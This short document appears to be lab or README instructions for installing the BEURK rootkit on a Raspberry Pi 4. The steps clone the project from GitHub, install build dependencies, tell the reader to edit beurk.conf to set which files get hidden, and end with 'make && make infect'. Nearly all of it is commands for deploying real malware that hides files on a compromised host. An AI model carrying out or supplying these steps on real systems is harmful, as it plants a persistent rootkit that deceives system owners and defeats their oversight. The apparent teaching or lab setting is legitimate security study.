1. If git is not installed on the RPi4 run: <br>
`apt-get install git`
2. Run on RPi4: <br>
`git clone https://github.com/unix-thrust/beurk`
3. Run on RPi4: <br>
`apt-get install libpcap-dev libpam-dev libssl-dev`<br>
 If you encounter issues on this step run: <br>
`apt-get update --fix-missing` <br>
And then rerun the previous line.
4. Run on RPi4:<br>
`cd beurk` <br>
5. Adjust beurk.conf, if you want to change the string that decides which files are hidden. If you do not want to use nano to adjust the conf file, feel free to use MobaXTerm's inbuilt editor.
6. Lastly to install the beurk rootkit run on RPi4: <br>
`make && make infect`

